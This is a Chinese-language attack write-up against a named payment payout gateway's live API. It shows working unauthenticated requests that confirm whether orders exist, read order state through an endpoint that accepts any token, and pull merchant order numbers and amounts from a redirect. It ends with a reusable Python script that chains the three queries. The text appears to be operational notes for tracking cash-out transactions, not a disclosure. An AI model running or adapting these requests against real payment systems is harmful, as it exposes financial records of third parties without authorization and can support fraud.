# XXPAY 代付网关 /api/linked/{orderNo} 未授权订单存在性 oracle

## 前置条件
- 网关公网可达（AWS ELB + nginx + Spring Boot），无需账号 / Cookie / 签名 / IP 白名单。
- 只需一个格式合法的网关订单号：`transferOrderNo`（`T…`）、`payOrderNo`（`S…`）或 `channelOrderNo`。
  来源：平台提现/充值记录、cashierUrl、异步回调日志、前端 JS、`/api/pay/return/inner` 的 302 Location。
- 全程只读，不要碰 `/api/transfer/create|close` 等写接口。

## 1. 存在性 / 状态 oracle：GET /api/linked/{orderNo}

已存在的订单（已关闭）：

```http
GET /api/linked/T2026110621376B49365 HTTP/1.1
Host: api.cashbtcpayin.com
User-Agent: Mozilla/5.0
```

```http
HTTP/1.1 200 OK
Content-Length: 15

Closed of trade
```

同样的 `S…` 单号也可用：

```http
GET /api/linked/S20261107003090F2027 HTTP/1.1
Host: api.cashbtcpayin.com
```

```http
HTTP/1.1 200 OK
Content-Length: 15

Closed of trade
```

不存在的订单（对照组，必须有）：

```http
GET /api/linked/zzz HTTP/1.1
Host: api.cashbtcpayin.com
```

```http
HTTP/1.1 500 Internal Server Error
Content-Type: application/json

{"timestamp":"2026-11-07T09:04:37.306+00:00","status":500,"error":"Internal Server Error","path":"/api/linked/zzz"}
```

判据：
- `200` + 正文 `Closed of trade`（15 字节）⇒ 订单存在且状态为已关闭。
- `500` + Spring 默认错误体 ⇒ 订单不存在 / 格式非法。
- 两个分支可区分，且响应体不是静态页 ⇒ 成立为存在性 oracle（仅实测到「已关闭」这一种状态文案，其他状态的返回文案未验证，不要臆断）。

## 2. 叠加：POST /api/cashier/state（token 不校验）

```http
POST /api/cashier/state HTTP/1.1
Host: api.cashbtcpayin.com
Content-Type: application/json

{"orderNo":"S20261107003090F2027","token":"x"}
```

```json
{"code":0,"msg":"SUCCESS","data":{"state":"6","returnUrl":"http://api.cashbtcpayin.com:80/api/pay/return/inner/S20261107003090F2027?status=6"}}
```

判据：`token` 传任意字符串即返回 `code=0`，说明该端点未校验会话/签名。
`state` 语义（实测汇总）：`1`=受理/处理中（**不等于到账**）、`3`=失败/拒绝（常伴 `errCode=inner:24` 收款方无效并退款）、`6`=关闭。

## 3. 叠加：GET /api/pay/return/inner/{orderNo}（未认证回显商户单号与金额）

```bash
curl -sS -i -m 20 'https://api.cashbtcpayin.com/api/pay/return/inner/S20261107003090F2027' | sed -n '1,12p'
```

```
HTTP/1.1 302 Found
Location: https://www.cashbtcpayin.com/result?status=failed&mchOrderNo=UPO-WcwM8TuIVsq8LPe6Q-Vzq&amount=2000
```

判据：302 的 `Location` 里出现 `mchOrderNo=`（平台商户单号）与 `amount=`（单位：分）。
注意不要加 `-L`，跟随跳转后就只剩结果页 200，看不到这两个参数。

## 4. 组合结论与边界

- 仅凭一个网关订单号即可拼出：**订单是否存在（oracle）+ 状态 state + 商户侧 mchOrderNo + 金额 amount（分）**。
- 这足以确认「平台提现单是否真的落到网关、落到什么状态」，是出金链路的落地判定工具。
- **`/api/linked` 200 不等于出金成功**；`state=1` 也不等于到账。只有平台侧提现单终态 + 实际到账证据才算成功（参见知识库 id=915：state=3 / errCode=inner:24 为退款失败路线）。
- `/api/transfer/*` 有 IP 白名单 + 签名，匿名直连在签名校验前被拒；本条目不声称可无凭据下单或放款。
- 契约补全看同网关 `/v3/api-docs`（知识库 id=923），其 paths 里有 `/api/transfer/*`、`/api/balance/query`、`/api/pay/notify/*` 与 `CreateTransferReq` schema。

## 5. 复用脚本骨架

```python
import requests
BASE = "https://api.cashbtcpayin.com"
S = requests.Session(); S.trust_env = False   # 不走环境代理

def exists(order_no):
    r = S.get(f"{BASE}/api/linked/{order_no}", timeout=15)
    return r.status_code, r.text[:64]

def state(order_no):
    r = S.post(f"{BASE}/api/cashier/state", json={"orderNo": order_no, "token": "x"}, timeout=15)
    return r.status_code, r.json()

def mch_info(order_no):
    r = S.get(f"{BASE}/api/pay/return/inner/{order_no}", allow_redirects=False, timeout=15)
    return r.status_code, r.headers.get("Location")

for no in ["T2026110621376B49365", "S20261107003090F2027", "zzz"]:
    print(no, exists(no), state(no) if no != "zzz" else "", mch_info(no) if no != "zzz" else "")
```

预期输出：前两个单号 `200 Closed of trade` + `state=6` + 302 Location 带 mchOrderNo/amount；`zzz` 为 `500`。
